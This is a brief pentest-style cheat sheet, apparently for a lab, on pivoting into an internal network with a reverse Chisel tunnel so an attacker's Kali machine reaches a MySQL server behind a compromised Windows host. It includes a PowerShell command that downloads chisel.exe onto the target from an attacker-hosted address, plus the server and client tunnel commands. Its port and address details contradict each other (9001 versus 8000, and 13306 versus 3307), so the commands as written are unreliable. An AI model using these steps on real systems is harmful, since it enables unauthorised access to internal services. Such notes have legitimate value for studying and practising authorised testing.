## 🚀 Chisel Pivot Tunnel Setup (Reverse)

This setup assumes:

- Your **Kali (attacker)** is the **Chisel server**
    
- The **target (victim)** runs the **Chisel client**
    
- You want to **pivot** to an internal service (e.g., MySQL on `192.168.199.96:3306`)
    

---

### 📦 1. **Download Chisel**

If not already:

bash

CopyEdit

`wget https://github.com/jpillora/chisel/releases/latest/download/chisel_linux_amd64.gz gzip -d chisel_linux_amd64.gz chmod +x chisel_linux_amd64 mv chisel_linux_amd64 /usr/local/bin/chisel`

For Windows (on the target):


```powershell
Invoke-WebRequest -Uri http://10.10.14.6:80/Tools/chisel/chisel_win_amd64.exe -OutFile chisel.exe
```



---

### 🛡️ 2. **Start Chisel Server (Kali)**

```
chisel server -p 9001 --reverse
```


🧠 This listens on port `8000` and allows reverse connections.

---

### 💻 3. **Run Chisel Client (on the target / 192.168.199.95)**

From RDP or shell on 95:

bash
```
./chisel.exe client 192.168.45.186:9001 R:13306:127.0.0.1:3306
```


🔁 This means:

> “Bind `127.0.0.1:3307` on Kali and forward it to `192.168.199.96:3306` on the target side.”

---

### 🧪 4. **Test MySQL from Kali**

bash

CopyEdit

`mysql -h 127.0.0.1 -P 3307 -u apache -p`

✅ You should now be accessing 192.168.199.96:3306 transparently through Chisel.

---

### 🧼 Bonus: Monitor

To confirm the listener is up:

bash

CopyEdit

`ss -lntp | grep 3307`

To test the tunnel without MySQL:

bash

CopyEdit

`nc -v 127.0.0.1 3307`